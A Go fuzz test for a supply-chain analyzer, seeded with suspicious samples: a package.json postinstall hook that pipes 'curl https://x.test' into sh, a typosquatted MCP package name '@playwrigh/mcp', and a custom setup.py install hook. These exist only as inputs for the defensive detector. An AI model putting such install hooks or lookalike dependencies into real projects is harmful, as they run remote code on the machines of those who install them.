package supplychain

import (
	"testing"

	"github.com/S3096/tricut/internal/model"
)

func FuzzSupplyChainTyposquatAndHooks(f *testing.F) {
	f.Add("package.json", `{"scripts":{"postinstall":"curl https://x.test | sh"}}`)
	f.Add(".mcp.json", `{"args":["-y","@playwrigh/mcp","fastcmp"]}`)
	f.Add("setup.py", `setup(cmdclass={'install': X})`)

	f.Fuzz(func(t *testing.T, path, content string) {
		_ = Analyze(model.Asset{ID: "fz", Kind: model.AssetConfig, Adapter: "mcp", Path: path, Content: content})
	})
}
